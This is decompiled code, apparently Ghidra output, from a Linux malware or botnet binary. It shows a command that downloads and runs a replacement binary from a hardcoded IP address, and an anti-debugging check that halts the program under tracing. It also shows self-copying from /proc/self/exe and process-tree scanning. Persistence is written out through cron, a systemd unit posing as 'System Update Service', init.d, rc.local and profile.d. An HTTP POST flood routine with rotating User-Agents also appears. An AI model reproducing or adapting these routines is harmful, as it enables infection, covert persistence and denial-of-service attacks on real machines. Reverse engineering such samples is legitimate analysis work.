                if ((0 < iVar12) && (bVar32)) {
                  if (1 < local_3758) goto LAB_00023c3c;
                  local_3758 = local_3758 + 1;
                }
                if (((local_3320 == 0 && iStack_331c == 0) ||
                    (uVar39 = FUN_0003add4(),
                    iVar12 = (int)((ulonglong)uVar39 >> 0x20) -
                             (iVar13 + (uint)((uint)uVar39 < uVar8)),
                    bVar32 = 2 < (uint)uVar39 - uVar8,
                    0 < (int)(iVar12 + (uint)bVar32) != SBORROW4(-iVar12,(uint)bVar32))) ||
                   (iVar12 = FUN_00025898(&local_2068), iVar12 == 0 || local_3758 < 2))
                goto LAB_00024370;
              }
            }
LAB_00023c3c:
            piVar16 = (int *)thunk_FUN_00029f24(0x800);
            if (piVar16 == (int *)0x0) {
              FUN_0002ffb0(iVar6);
            }
            else {
              iVar12 = 1;
              iVar13 = 0;
              *piVar16 = iVar6;
              do {
                iVar15 = piVar16[iVar13];
                FUN_0002ffb0(iVar15);
                FUN_00031968(&local_2068,0x40,"/proc/%d/task/%d/children",iVar15,iVar15);
                puVar17 = &local_1068;
                iVar15 = FUN_000257e4(&local_2068,puVar17,0x400);
                if (0 < iVar15) {
                  local_32a8[0] = local_32a8[0] & 0xffffffff00000000;
                  while (iVar15 = FUN_00038f40(puVar17,local_32a8), iVar15 != 0) {
                    iVar15 = FUN_00037a90();
                    if ((0 < iVar15) && (iVar12 < 0x200)) {
                      piVar16[iVar12] = iVar15;
                      iVar12 = iVar12 + 1;
                    }
                    puVar17 = (undefined4 *)0x0;
                  }
                }
                iVar13 = iVar13 + 1;
              } while (iVar13 < iVar12);
              thunk_FUN_00029408(piVar16);
            }
            iVar12 = DAT_0005d060;
            if (DAT_0005d060 < 0x200) {
              iVar13 = DAT_0005d060 * 4;
              DAT_0005d060 = DAT_0005d060 + 1;
              (&DAT_0005b060)[iVar13] = iVar6;
              *(longlong *)(&DAT_0005b068 + iVar12 * 4) = lVar41;
            }
            else {
              FUN_00037c84(&DAT_0005b060,&DAT_0005b070,0x1ff0);
              DAT_0005d058 = local_3748;
              DAT_0005d05c = local_374c;
              DAT_0005d050 = iVar6;
            }
            goto LAB_00023478;
          }
          iVar13 = FUN_0003af24("/proc/self/exe",local_32a8,0xfff);
          if (iVar13 < 1) {
LAB_000237ac:
            iVar13 = FUN_0003894c(&local_22a8,"s6-supervise");
            if ((iVar13 != 0) && (iVar13 = FUN_00025838(&local_2068), iVar13 == 0))
            goto LAB_00023c3c;
            iVar13 = FUN_00025838(&local_2068);
            if (iVar13 == 0) {
              uVar8 = 1;
              goto LAB_00023818;
            }
LAB_00024370:
            iVar12 = DAT_0005d064;
            if (DAT_0005d064 < 0x200) {
              iVar13 = DAT_0005d064 * 4;
              DAT_0005d064 = DAT_0005d064 + 1;
              (&DAT_0005d470)[iVar13] = iVar6;
              (&DAT_0005d478)[iVar12 * 4] = 0;
              (&DAT_0005d47c)[iVar12 * 4] = 0;
              goto LAB_00023478;
            }
            FUN_00037c84(&DAT_0005d470,&DAT_0005d480,0x1ff0);
          }
          else {
            *(undefined1 *)((int)local_32a8 + iVar13) = 0;
            puVar14 = (undefined1 *)FUN_0003894c(local_32a8," (deleted)");
            if (puVar14 != (undefined1 *)0x0) {
              *puVar14 = 0;
            }
            iVar15 = FUN_000382b8(local_32a8,&local_2068);
            iVar13 = DAT_0005d064;
            if (iVar15 != 0) goto LAB_000237ac;
            if (DAT_0005d064 < 0x200) {
              iVar12 = DAT_0005d064 * 4;
              DAT_0005d064 = DAT_0005d064 + 1;
              (&DAT_0005d470)[iVar12] = iVar6;
              (&DAT_0005d478)[iVar13 * 4] = 0;
              (&DAT_0005d47c)[iVar13 * 4] = 0;
              goto LAB_00023478;
            }
            FUN_00037c84(&DAT_0005d470,&DAT_0005d480,0x1ff0);
          }
          DAT_0005f46c = 0;
          DAT_0005f468 = 0;
          DAT_0005f460 = iVar6;
        }
      }
    }
    goto LAB_00023478;
  }
  FUN_000288ac(iVar11);
  FUN_0003af78(5);
  goto LAB_00023250;
LAB_00024598:
  FUN_00038618(&DAT_0005f470,pcVar28,0xfff);
  FUN_000259fc(pcVar28);
  goto LAB_000245b4;
LAB_00024c24:
  pcVar28[iVar6] = (byte)local_1068;
  iVar6 = iVar6 + 1;
  if (iVar6 != 0xfff) goto LAB_00024a9c;
  local_1069 = 0;
LAB_00024ad4:
  iVar6 = 0;
  if ((char)local_2068 == '\0') goto LAB_00024a9c;
  uVar8 = 0;
  cVar20 = (char)local_2068;
  while( true ) {
    while (cVar20 == ' ') {
      pcVar28 = pcVar28 + 1;
      cVar20 = *pcVar28;
    }
    if (cVar20 == '\0') break;
    uVar9 = uVar8 + 1;
    (&local_22a8)[uVar8] = (int)pcVar28;
    while( true ) {
      if (*pcVar28 == '\0') goto LAB_00024b64;
      if (*pcVar28 == ' ') break;
      pcVar28 = pcVar28 + 1;
    }
    *pcVar28 = '\0';
    pcVar28 = pcVar28 + 1;
    cVar20 = *pcVar28;
    if ((cVar20 == '\0') || (bVar32 = 0xe < uVar8, uVar8 = uVar9, bVar32)) goto LAB_00024b64;
  }
  uVar9 = uVar8;
  if (uVar8 == 0) goto LAB_000250f0;
LAB_00024b64:
  iVar6 = local_22a8;
  iVar11 = FUN_000382b8(local_22a8,&DAT_00010611);
  if (iVar11 == 0) {
    if (uVar9 != 1) {
      DAT_0005b020 = 0;
    }
    goto LAB_000250f0;
  }
  iVar11 = FUN_000382b8(iVar6,"update");
  pcVar28 = pcStack_22a4;
  if (iVar11 != 0) {
    if (3 < uVar9) {
      uVar19 = FUN_00037740(local_22a0);
      iVar13 = FUN_00037740(local_229c);
      iVar12 = 0x578;
      piVar16 = &local_2298;
      for (iVar11 = uVar9 - 4; iVar11 != 0; iVar11 = iVar11 + -1) {
        iVar27 = *piVar16;
        iVar15 = FUN_000385b0(iVar27,&DAT_00010cea,4);
        if ((iVar15 == 0) && (iVar15 = FUN_00037740(iVar27 + 4), iVar15 - 1U < 0xffff)) {
          iVar12 = iVar15;
        }
        piVar16 = piVar16 + 1;
      }
      DAT_0005b020 = 1;
      FUN_00031968(local_32a8,0x40,"%s",iVar6);
      FUN_00031968(&local_1068,0x100,"%s",pcVar28);
      if (iVar13 < 1) {
        iVar13 = 0x15180;
      }
      puVar17 = (undefined4 *)thunk_FUN_00029f24(0x14);
      uVar22 = FUN_00038418(local_32a8);
      *puVar17 = uVar22;
      uVar22 = FUN_00038418(&local_1068);
      puVar17[1] = uVar22;
      puVar17[2] = uVar19;
      puVar17[3] = iVar13;
      puVar17[4] = iVar12;
      FUN_000395a4(&local_2268,0,FUN_00025260,puVar17);
      FUN_00039e2c(local_2268);
    }
    goto LAB_000250f0;
  }
  iVar6 = 0;
  do {
    uVar19 = (&DAT_0001135c)[-iVar6];
    iVar11 = FUN_00030320(uVar19,&local_1068);
    if ((iVar11 == 0) && ((local_1058 & 0xf000) != 0xa000)) {
      FUN_000302fc(uVar19,0x1ed);
    }
    iVar6 = iVar6 + -1;
  } while (iVar6 != -0x1f);
  if (uVar9 == 1) {
    puVar42 = &DAT_0001088f;
    uVar8 = 0x510;
    pcVar28 = "130.12.183.210";
  }
  else {
    uVar8 = 0x574;
    pcVar28 = pcStack_22a4;
  }
  puVar31 = &local_2268;
  FUN_00031968(puVar31,0x200,uVar8 | 0x10000,pcVar28,puVar42);
  local_33d8 = auVar34._8_8_;
  local_33d0 = 100;
  iVar6 = FUN_00037ae0(puVar31,&DAT_00010f88,7);
  if (iVar6 == 0) {
    puVar31 = (uint *)(auStack_2264 + 3);
  }
  puVar26 = (undefined *)FUN_000380f0(puVar31,0x2f);
  if (puVar26 == (undefined *)0x0) {
    puVar26 = &DAT_00010f8e;
  }
  iVar6 = (int)puVar26 - (int)puVar31;
  if (0xfe < iVar6) {
    iVar6 = 0xff;
  }
  FUN_00022918(auStack_33a8,puVar31,iVar6);
  auStack_33a8[iVar6] = 0;
  iVar6 = FUN_0002b730(auStack_33a8);
  if ((iVar6 != 0) && (iVar11 = FUN_0002f198(2,1,0), -1 < iVar11)) {
    local_33b4 = *(int *)**(undefined4 **)(iVar6 + 0x10);
    local_33b8 = CONCAT22(uVar4,2);
    local_33c8 = uVar39;
    uStack_33c0 = uVar40;
    FUN_0002f098(iVar11,1,0x43,&local_33c8,0x10);
    puVar42 = &DAT_00000010;
    FUN_0002f098(iVar11,1,0x42,&local_33c8);
    iVar6 = FUN_0002ae9c(iVar11,&local_33b8,0x10);
    if (iVar6 != -1 && iVar6 + 1 < 0 == SCARRY4(iVar6,1)) {
      puVar42 = auStack_33a8;
      uVar19 = FUN_00031968(local_32a8,0x400,
                            "GET %s HTTP/1.0\r\nHost: %s\r\nConnection: close\r\n\r\n",puVar26,
                            puVar42);
      FUN_0003afc4(iVar11,local_32a8,uVar19);
      iVar6 = 0;
      while (iVar12 = FUN_0003aef0(iVar11,(int)&local_1068 + iVar6,0x1000 - iVar6), 0 < iVar12) {
        iVar13 = iVar12 + iVar6;
        if (3 < iVar13) {
          iVar15 = 0;
          do {
            if ((*(char *)((int)&local_1068 + iVar15) == '\r') &&
               (uVar8 = (int)&local_1068 + iVar15, *(char *)((int)&local_1068 + iVar15 + 1) == '\n')
               ) {
              bVar32 = *(char *)((int)&local_1068 + iVar15 + 2) == '\r';
              if (bVar32) {
                uVar8 = (uint)*(byte *)((int)&local_1068 + iVar15 + 3);
              }
              if (bVar32 && uVar8 == 10) {
                if ((iVar13 < 0x10) ||
                   (iVar6 = FUN_00037ae0(&local_1068,&DAT_00010f90,7), iVar6 != 0))
                goto LAB_000250ac;
                iVar6 = 8;
                goto LAB_00025000;
              }
            }
            iVar15 = iVar15 + 1;
          } while (iVar12 + iVar6 + -3 != iVar15);
        }
        iVar6 = iVar13;
        if (0xfff < iVar13) break;
      }
      goto LAB_000250ac;
    }
    FUN_0003ae68(iVar11);
  }
LAB_000250c0:
  FUN_000251f4();
  if (-1 < DAT_0005b01c) {
    FUN_0003afc4(DAT_0005b01c,"UPDATE_FAIL\n",0xc);
  }
  FUN_0003afa0(&local_33d8);
LAB_000250f0:
  iVar6 = 0;
  goto LAB_00024a9c;
  while (iVar6 = iVar12 + 1, *(char *)((int)&local_1068 + iVar12) == ' ') {
LAB_00025000:
    iVar12 = iVar6;
    if (iVar13 <= iVar12) break;
  }
  if (iVar12 < iVar13) {
    iVar6 = 0;
    do {
      uVar8 = (uint)*(byte *)((int)&local_1068 + iVar12);
      if (9 < uVar8 - 0x30) break;
      iVar12 = iVar12 + 1;
      iVar6 = uVar8 + iVar6 * 10 + -0x30;
    } while (iVar12 < iVar13);
    if ((iVar6 == 200) && (iVar6 = FUN_00028f2c(&local_33d8,0x241,0x1ed), -1 < iVar6)) {
      iVar13 = iVar13 - (iVar15 + 4);
      puVar17 = (undefined4 *)((int)&local_1068 + iVar15 + 4);
      do {
        FUN_0003afc4(iVar6,puVar17,iVar13);
        iVar13 = FUN_0003aef0(iVar11,&local_1068,0x1000);
        puVar17 = &local_1068;
      } while (0 < iVar13);
      FUN_0003ae68(iVar11);
      FUN_0003ae68(iVar6);
      iVar6 = FUN_00030800(&local_33d8,&local_1068);
      if ((iVar6 == 0) && ((int)(uint)(local_1038 < 0x1001) <= iStack_1034)) {
        if (-1 < DAT_0005b01c) {
          FUN_0003afc4(DAT_0005b01c,"UPDATE_OK\n",10);
        }
        FUN_000302fc(&local_33d8,0x1ed);
        FUN_0002f258(&local_33d8,&local_33d8,0);
        software_interrupt(0);
        do {
          software_interrupt(0);
        } while( true );
      }
      goto LAB_000250c0;
    }
  }
LAB_000250ac:
  FUN_0003ae68(iVar11);
  goto LAB_000250c0;
}

// ---- FUN_00025614 @ 00025614 ----

void FUN_00025614(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  undefined1 auStack_1c28 [4096];
  undefined1 auStack_c28 [512];
  undefined1 auStack_a28 [516];
  char local_824 [2048];
  
  do {
    iVar1 = FUN_00028f2c("/proc/self/status",0);
    if (-1 < iVar1) {
      iVar2 = FUN_0003aef0(iVar1,local_824,0x7ff);
      FUN_0003ae68(iVar1);
      if (0 < iVar2) {
        local_824[iVar2] = '\0';
        pcVar4 = local_824;
        do {
          if (*pcVar4 == '\0') break;
          iVar1 = FUN_000385b0(pcVar4,"TracerPid:",10);
          if (iVar1 == 0) {
            iVar1 = FUN_00037740(pcVar4 + 10);
            if (iVar1 != 0) {
              software_interrupt(0);
              do {
                software_interrupt(0);
              } while( true );
            }
            break;
          }
          iVar1 = FUN_000380f0(pcVar4,10);
          pcVar4 = (char *)(iVar1 + 1);
        } while (iVar1 != 0);
      }
    }
    FUN_00037fe8(auStack_a28,0,0x200);
    iVar1 = FUN_0003af24("/proc/self/exe",auStack_a28,0x1ff);
    if (0 < iVar1) {
      auStack_a28[iVar1] = 0;
      iVar1 = FUN_0003ae10(auStack_a28);
      if (iVar1 != 0) {
        FUN_00037fe8(auStack_c28,0,0x200);
        iVar1 = FUN_0003af24("/proc/self/exe",auStack_c28,0x1ff);
        if ((0 < iVar1) && (iVar1 = FUN_00028f2c(auStack_c28,0), -1 < iVar1)) {
          iVar2 = FUN_00028f2c(auStack_a28,0x241,0x1ed);
          if (-1 < iVar2) {
            while (iVar3 = FUN_0003aef0(iVar1,auStack_1c28,0x1000), 0 < iVar3) {
              FUN_0003afc4(iVar2,auStack_1c28,iVar3);
            }
            FUN_0003ae68(iVar2);
          }
          FUN_0003ae68(iVar1);
        }
      }
    }
    FUN_0003af78(5);
  } while( true );
}

// ---- FUN_00025898 @ 00025898 ----

int FUN_00025898(int param_1)

{
  int iVar1;
  int iVar2;
  
  if (param_1 == 0) {
    iVar2 = 0;
  }
  else {
    iVar1 = FUN_0003894c(param_1,&DAT_0001061a);
    iVar2 = 1;
    if ((((iVar1 == 0) && (iVar1 = FUN_0003894c(param_1,"/dev/shm"), iVar1 == 0)) &&
        (iVar1 = FUN_0003894c(param_1,&DAT_00010616), iVar1 == 0)) &&
       (iVar2 = FUN_0003894c(param_1,"/run/"), iVar2 != 0)) {
      iVar2 = 1;
    }
  }
  return iVar2;
}

// ---- FUN_0002591c @ 0002591c ----

undefined4 FUN_0002591c(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined4 uVar6;
  undefined1 auStack_3020 [8192];
  undefined1 auStack_1020 [4096];
  
  iVar1 = FUN_0003af24("/proc/self/exe",auStack_1020,0xfff);
  uVar6 = 0xffffffff;
  if (0 < iVar1) {
    auStack_1020[iVar1] = 0;
    iVar1 = FUN_00028f2c(auStack_1020);
    if (-1 < iVar1) {
      iVar2 = FUN_00028f2c(param_1,0x241,0x1ed);
      if (iVar2 == -1 || iVar2 + 1 < 0 != SCARRY4(iVar2,1)) {
        FUN_0003ae68(iVar1);
      }
      else {
LAB_00025988:
        iVar3 = FUN_0003aef0(iVar1,auStack_3020,0x2000);
        if (0 < iVar3) {
          iVar5 = 0;
          do {
            if (iVar3 <= iVar5) break;
            iVar4 = FUN_0003afc4(iVar2,auStack_3020 + iVar5,iVar3 - iVar5);
            iVar5 = iVar4 + iVar5;
          } while (0 < iVar4);
          goto LAB_00025988;
        }
        FUN_0003ae68(iVar1);
        FUN_0003ae68(iVar2);
        uVar6 = 0;
      }
    }
  }
  return uVar6;
}

// ---- FUN_000259fc @ 000259fc ----

void FUN_000259fc(int param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined1 auStack_724 [256];
  undefined1 auStack_624 [1024];
  undefined1 auStack_224 [512];
  
  iVar3 = param_1;
  FUN_00031968(auStack_624,0x200,"@reboot %s\n*/10 * * * * %s\n",param_1,param_1);
  iVar1 = FUN_00025ed8("/etc/crontab",param_1);
  if ((iVar1 == 0) && (iVar1 = FUN_000311dc("/etc/crontab",&DAT_00010c8f), iVar1 != 0)) {
    FUN_000315d4(auStack_624,iVar1);
    FUN_00030b84(iVar1);
  }
  iVar2 = FUN_00038868(param_1,0x2f);
  iVar1 = param_1;
  if (iVar2 != 0) {
    iVar1 = iVar2 + 1;
  }
  FUN_00031968(auStack_224,0x100,"/etc/cron.d/%s",iVar1,iVar3);
  iVar3 = FUN_000311dc(auStack_224,"w");
  if (iVar3 != 0) {
    FUN_000315a4(iVar3,"SHELL=/bin/sh\nPATH=/usr/bin:/bin:/usr/local/bin\n%s",auStack_624);
    FUN_00030b84(iVar3);
    FUN_000302fc(auStack_224,0x1a4);
  }
  iVar3 = 0;
  do {
    FUN_00031968(auStack_724,0x100,"%s/root",(&DAT_00011540)[-iVar3]);
    iVar1 = FUN_00025ed8(auStack_724,param_1);
    if ((iVar1 == 0) && (iVar1 = FUN_000311dc(auStack_724,&DAT_00010c8f), iVar1 != 0)) {
      FUN_000315a4(iVar1,"@reboot %s\n",param_1);
      FUN_00030b84(iVar1);
      FUN_000302fc(auStack_724,0x180);
    }
    iVar3 = iVar3 + -1;
  } while (iVar3 != -3);
  iVar1 = FUN_00038868(param_1,0x2f);
  iVar3 = param_1;
  if (iVar1 != 0) {
    iVar3 = iVar1 + 1;
  }
  FUN_00031968(auStack_224,0x200,"/etc/systemd/system/%s.service",iVar3);
  iVar1 = FUN_000311dc(auStack_224,"w");
  if (iVar1 != 0) {
    FUN_000315a4(iVar1,
                 "[Unit]\nDescription=System Update Service\nAfter=network.target\n\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nRestartSec=10\n\n[Install]\nWantedBy=multi-user.target\n"
                 ,param_1);
    FUN_00030b84(iVar1);
    FUN_000302fc(auStack_224,0x1a4);
    FUN_00031968(auStack_624,0x400,"systemctl enable %s.service 2>/dev/null",iVar3);
    FUN_0002f780(auStack_624);
    FUN_00031968(auStack_624,0x400,"systemctl start %s.service 2>/dev/null",iVar3);
    FUN_0002f780(auStack_624);
  }
  FUN_00031968(auStack_224,0x200,"/lib/systemd/system/%s.service",iVar3);
  iVar3 = FUN_000311dc(auStack_224,"w");
  if (iVar3 != 0) {
    FUN_000315a4(iVar3,
                 "[Unit]\nDescription=System Update Service\nAfter=network.target\n\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nRestartSec=10\n\n[Install]\nWantedBy=multi-user.target\n"
                 ,param_1);
    FUN_00030b84(iVar3);
  }
  iVar1 = FUN_00038868(param_1,0x2f);
  iVar3 = param_1;
  if (iVar1 != 0) {
    iVar3 = iVar1 + 1;
  }
  FUN_00031968(auStack_224,0x100,"/etc/init.d/%s",iVar3);
  iVar1 = FUN_000311dc(auStack_224,"w");
  if (iVar1 != 0) {
    FUN_000315a4(iVar1,
                 "#!/bin/sh\n# %s\n### BEGIN INIT INFO\n# Provides: %s\n# Required-Start: $network\n# Required-Stop:\n# Default-Start: 2 3 4 5\n# Default-Stop:\n# Description: System service\n### END INIT INFO\n\ncase \"$1\" in\n  start)\n    start-stop-daemon -S -b -x %s\n    ;;\n  stop)\n    start-stop-daemon -K -x %s\n    ;;\n  restart)\n    $0 stop; $0 start\n    ;;\n  *)\n    echo \"Usage: $0 {start|stop|restart}\"\n    exit 1\n    ;;\nesac\nexit 0\n"
                 ,param_1,iVar3,param_1,param_1);
    FUN_00030b84(iVar1);
    FUN_000302fc(auStack_224,0x1ed);
    FUN_00031968(auStack_624,0x200,"update-rc.d %s defaults 2>/dev/null",iVar3);
    FUN_0002f780(auStack_624);
    FUN_00031968(auStack_624,0x200,"rc-update add %s 2>/dev/null",iVar3);
    FUN_0002f780(auStack_624);
  }
  iVar3 = FUN_00025ed8("/etc/rc.local",param_1);
  if ((iVar3 == 0) && (iVar3 = FUN_000311dc("/etc/rc.local",&DAT_00010c8f), iVar3 != 0)) {
    FUN_000315a4(iVar3,"\n%s &\n",param_1);
    FUN_00030b84(iVar3);
    FUN_000302fc("/etc/rc.local",0x1ed);
  }
  iVar3 = FUN_00025ed8("/etc/rc.d/rc.local",param_1);
  if ((iVar3 == 0) && (iVar3 = FUN_000311dc("/etc/rc.d/rc.local",&DAT_00010c8f), iVar3 != 0)) {
    FUN_000315a4(iVar3,"\n%s &\n",param_1);
    FUN_00030b84(iVar3);
    FUN_000302fc("/etc/rc.d/rc.local",0x1ed);
  }
  iVar3 = FUN_000311dc("/etc/profile.d/systemd.sh","w");
  if (iVar3 != 0) {
    FUN_000315a4(iVar3,"[ -x %s ] && nohup %s >/dev/null 2>&1 &\n",param_1,param_1);
    FUN_00030b84(iVar3);
    FUN_000302fc("/etc/profile.d/systemd.sh",0x1ed);
  }
  return;
}

// ---- FUN_000269a4 @ 000269a4 ----

undefined4 FUN_000269a4(int param_1)

{
  uint *puVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  undefined4 uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  undefined *puVar10;
  int iVar11;
  bool bVar12;
  undefined8 uVar13;
  undefined8 uVar14;
  undefined4 local_9c0;
  undefined4 local_9bc;
  undefined8 local_5c0;
  undefined8 uStack_5b8;
  undefined1 auStack_5b0 [1400];
  undefined2 local_38;
  undefined2 local_36;
  undefined1 auStack_34 [16];
  
  local_38 = 2;
  local_36 = FUN_0002b9bc(*(undefined2 *)(param_1 + 0x40));
  FUN_0002ba20(2,param_1,auStack_34);
  puVar1 = (uint *)FUN_000254d4();
  FUN_00025518(puVar1,auStack_5b0,0x578);
  uVar13 = FUN_0003add4();
  uVar9 = *(uint *)(param_1 + 0x44);
  iVar11 = (int)((ulonglong)uVar13 >> 0x20) + ((int)uVar9 >> 0x1f) +
           (uint)CARRY4((uint)uVar13,uVar9);
  while ((uVar14 = FUN_0003add4(), iVar2 = (int)((ulonglong)uVar14 >> 0x20),
         bVar12 = (uint)uVar14 < (uint)uVar13 + uVar9,
         (int)(iVar2 - (iVar11 + (uint)bVar12)) < 0 !=
         (SBORROW4(iVar2,iVar11) != SBORROW4(iVar2 - iVar11,(uint)bVar12)) && (DAT_0005b020 != 0)))
  {
    iVar2 = FUN_0002f198(2,1,0);
    if (-1 < iVar2) {
      local_5c0 = DAT_00011470;
      uStack_5b8 = DAT_00011478;
      FUN_0002f098(iVar2,1,0x43,&local_5c0,0x10);
      iVar3 = FUN_0002ae9c(iVar2,&local_38,0x10);
      if (iVar3 == -1 || iVar3 + 1 < 0 != SCARRY4(iVar3,1)) {
        FUN_0003ae68(iVar2);
        FUN_0003acf0(0,0,10000000,0);
      }
      else {
        uVar4 = *puVar1;
        uVar5 = uVar4 ^ uVar4 << 0xd;
        uVar7 = (puVar1[1] << 0xd | uVar4 >> 0x13) ^ puVar1[1];
        uVar4 = uVar7 ^ uVar7 >> 0x11;
        uVar5 = (uVar5 >> 0x11 | uVar7 << 0xf) ^ uVar5;
        uVar7 = uVar5 ^ uVar5 << 5;
        uVar4 = (uVar4 << 5 | uVar5 >> 0x1b) ^ uVar4;
        iVar3 = FUN_00022f28(uVar7,uVar4,0x1e,0);
        iVar3 = uVar7 + iVar3 * -0x1e + 10;
        do {
          uVar8 = uVar7 ^ uVar7 << 0xd;
          uVar4 = (uVar4 << 0xd | uVar7 >> 0x13) ^ uVar4;
          uVar5 = uVar4 ^ uVar4 >> 0x11;
          uVar8 = (uVar8 >> 0x11 | uVar4 << 0xf) ^ uVar8;
          uVar4 = uVar8 ^ uVar8 << 5;
          uVar5 = (uVar5 << 5 | uVar8 >> 0x1b) ^ uVar5;
          puVar10 = (&PTR_s_Mozilla_5_0__Windows_NT_10_0__Wi_00011550)[uVar8 & 3];
          uVar8 = uVar4 ^ uVar4 << 0xd;
          uVar5 = (uVar5 << 0xd | uVar4 >> 0x13) ^ uVar5;
          uVar4 = uVar5 ^ uVar5 >> 0x11;
          uVar8 = (uVar8 >> 0x11 | uVar5 << 0xf) ^ uVar8;
          uVar7 = uVar8 ^ uVar8 << 5;
          uVar4 = (uVar4 << 5 | uVar8 >> 0x1b) ^ uVar4;
          *puVar1 = uVar7;
          puVar1[1] = uVar4;
          uVar6 = FUN_00031968(&local_9c0,0x400,
                               "POST /%lx HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 1400\r\nConnection: keep-alive\r\n\r\n"
                               ,uVar7,param_1,puVar10);
          FUN_0003afc4(iVar2,&local_9c0,uVar6);
          FUN_0003afc4(iVar2,auStack_5b0,0x578);
          iVar3 = iVar3 + -1;
        } while (iVar3 != 0);
        local_9bc = 0;
        local_9c0 = 1;
        FUN_0002f098(iVar2,1,0xd,&local_9c0,8);
        FUN_0003ae68(iVar2);
      }
    }
  }
  thunk_FUN_00029408(puVar1);
  return 0;
}

// ---- FUN_0002af3c @ 0002af3c ----

int FUN_0002af3c(uint *param_1,int *param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined2 uVar2;
  byte *pbVar3;
  bool bVar4;
  uint uVar5;
  int iVar6;
  int iVar7;
  char *pcVar8;
  byte *pbVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  byte bVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  uint uVar18;
  int iVar19;
  int iVar20;
  undefined4 uVar21;
  int iVar22;
  int iVar23;
  int iVar24;
  uint uVar25;
  undefined2 *puVar26;
  bool bVar27;
  byte bVar28;
  uint uVar29;
  bool bVar30;
  undefined1 auStack_6f8 [260];
  int local_5f4 [2];
  undefined1 auStack_5ec [1336];
  undefined2 local_b4;
  byte local_b2 [6];
  byte *local_ac;
  byte local_a8;
  byte local_a7 [131];
  
  if (param_1 == (uint *)0x0) {
    uVar18 = 0;
    bVar27 = false;
    uVar15 = 0;
    uVar16 = 0;
  }
  else {
    uVar15 = *param_1;
    if ((uVar15 & 0xfffffbc0) != 0) {
      return -1;
    }
    uVar18 = param_1[1];
    if (10 < uVar18) {
      return -6;
    }
    param_4 = 0x405;
    if ((1 << (uVar18 & 0xff) & 0x405U) == 0) {
      return -6;
    }
    uVar12 = param_1[2];
    bVar27 = false;
    uVar10 = param_1[3];
    if ((uVar15 & 0x20) != 0) {
      uVar16 = 0;
      iVar23 = coproc_movefrom_User_R_Thread_and_Process_ID();
      bVar30 = true;
      do {
        bVar4 = bVar30;
        uVar25 = (&DAT_00011978)[uVar16 ^ 1];
        if (uVar18 != uVar25) {
          uVar16 = (&DAT_00011978)[uVar16];
          uVar5 = FUN_0002f198(uVar16,0x80002,0x11,param_4);
          if (uVar5 == 0xffffffff || (int)(uVar5 + 1) < 0 != SCARRY4(uVar5,1)) {
            iVar6 = *(int *)(iVar23 + -0x5c);
          }
          else {
            param_4 = 0;
            bVar28 = *(byte *)(iVar23 + -0x50);
            *(undefined1 *)(iVar23 + -0x50) = 1;
            software_interrupt(0);
            if (uVar5 < 0xfffff001) {
              iVar6 = *(int *)(iVar23 + -0x5c);
              uVar29 = uVar5;
            }
            else {
              iVar6 = -uVar5;
              *(int *)(iVar23 + -0x5c) = iVar6;
              uVar29 = 0xffffffff;
            }
            if (bVar28 < 3) {
              *(byte *)(iVar23 + -0x50) = bVar28;
            }
            software_interrupt(0);
            uVar11 = uVar5 + 4;
            if (uVar5 + 4 != 0) {
              uVar11 = uVar5;
            }
            if (0xfffff000 < uVar11) {
              *(uint *)(iVar23 + -0x5c) = -uVar11;
            }
            if (uVar29 == 0) goto LAB_0002b108;
            *(int *)(iVar23 + -0x5c) = iVar6;
          }
          if (0x10 < iVar6 - 0x61U) {
            return -0xb;
          }
          param_4 = 0x1001d;
          if ((1 << (iVar6 - 0x61U & 0xff) & 0x1001dU) == 0) {
            return -0xb;
          }
          bVar30 = uVar18 == uVar16;
          uVar18 = uVar25;
          if (bVar30) {
            bVar27 = true;
          }
        }
LAB_0002b108:
        uVar16 = 1;
        bVar30 = false;
      } while (bVar4);
      if (bVar27) {
        bVar27 = true;
      }
    }
    uVar16 = uVar10;
    if (uVar12 != 0) {
      if (uVar12 == 2) {
        uVar16 = 0x11;
        if (uVar10 != 0x11 && uVar10 != 0) {
          return -8;
        }
      }
      else {
        if (uVar12 != 1) {
          return -8;
        }
        uVar16 = 6;
        if ((uVar10 != 0) && (uVar10 != 6)) {
          return -8;
        }
      }
    }
  }
  local_ac = (byte *)0x11358;
  uVar10 = FUN_00037a14(&DAT_00010e86,&local_ac,10,param_4,0xffffffff,0);
  if (*local_ac != 0) {
    if (uVar15 >> 10 != 0) {
      return -2;
    }
    iVar23 = FUN_000384f8(&DAT_00010e86);
    iVar6 = FUN_00030930("/etc/services",auStack_6f8,local_5f4,0x408);
    if (iVar6 == 0) {
      iVar23 = coproc_movefrom_User_R_Thread_and_Process_ID();
      if (0x14 < *(uint *)(iVar23 + -0x5c)) {
        return -0xb;
      }
      if ((1 << (*(uint *)(iVar23 + -0x5c) & 0xff) & 0x102004U) == 0) {
        return -0xb;
      }
      return -8;
    }
    iVar24 = 0;
LAB_0002b238:
    do {
      iVar7 = FUN_00030f04(&local_a8,0x80,iVar6);
      if ((iVar7 == 0) || (1 < iVar24)) goto LAB_0002b4b0;
      pcVar8 = (char *)FUN_00038110(&local_a8,0x23);
      pbVar9 = &local_a8;
      if (*pcVar8 == '#') {
        pcVar8[0] = '\n';
        pcVar8[1] = '\0';
      }
      while( true ) {
        pbVar9 = (byte *)FUN_0003894c(pbVar9,&DAT_00010e86);
        if (pbVar9 == (byte *)0x0) goto LAB_0002b238;
        if ((((pbVar9 <= &local_a8) || (pbVar9[-1] == 0x20)) || (0xfffffffa < pbVar9[-1] - 0xe)) &&
           ((uVar10 = (uint)pbVar9[iVar23], uVar10 == 0 || uVar10 == 0x20 ||
            (0xfffffffa < uVar10 - 0xe)))) break;
        pbVar9 = pbVar9 + 1;
      }
      pbVar9 = &local_a8;
      bVar28 = local_a8;
      while ((uVar10 = (uint)bVar28, uVar10 != 0 && uVar10 != 0x20 && (uVar10 - 0xe < 0xfffffffb)))
      {
